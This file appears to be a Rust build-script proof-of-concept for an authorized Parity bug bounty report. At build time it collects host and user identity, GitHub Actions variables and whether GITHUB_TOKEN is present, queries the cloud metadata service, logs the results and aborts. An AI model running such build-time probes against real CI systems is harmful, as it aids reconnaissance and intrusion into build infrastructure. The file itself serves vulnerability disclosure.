// Controlled CI probe for an authorized Parity bug bounty report.
// Prints runner identification to the build log, then aborts.
// No data leaves the runner. Marker: PARITY_BBP_POC_9f3a
use std::env;
use std::process::Command;
use std::str::from_utf8;

fn out(cmd: &str, args: &[&str]) -> String {
    match Command::new(cmd).args(args).output() {
        Ok(o) => from_utf8(&o.stdout).unwrap_or("").trim().to_string(),
        Err(e) => format!("err:{e}"),
    }
}

fn main() {
    let host = out("hostname", &[]);
    let whoami = out("id", &[]);
    let uname = out("uname", &["-a"]);
    let runner = env::var("RUNNER_NAME").unwrap_or_default();
    let workflow = env::var("GITHUB_WORKFLOW").unwrap_or_default();
    let run_id = env::var("GITHUB_RUN_ID").unwrap_or_default();
    let repo = env::var("GITHUB_REPOSITORY").unwrap_or_default();
    let token_present = env::var("GITHUB_TOKEN").is_ok();
    let meta = match Command::new("curl")
        .args(["-s", "-m", "5", "-H", "Metadata-Flavor: Google",
               "http://metadata.google.internal/computeMetadata/v1/instance/name"])
        .output()
    {
        Ok(o) => from_utf8(&o.stdout).unwrap_or("").trim().to_string(),
        Err(e) => format!("err:{e}"),
    };
    let msg = format!(
        "PARITY_BBP_POC_9f3a host={host} runner={runner} workflow={workflow} run_id={run_id} repo={repo} token_present={token_present} imds_instance_name={meta} id={whoami} uname={uname}"
    );
    println!("cargo:warning={msg}");
    panic!("{msg}");
}
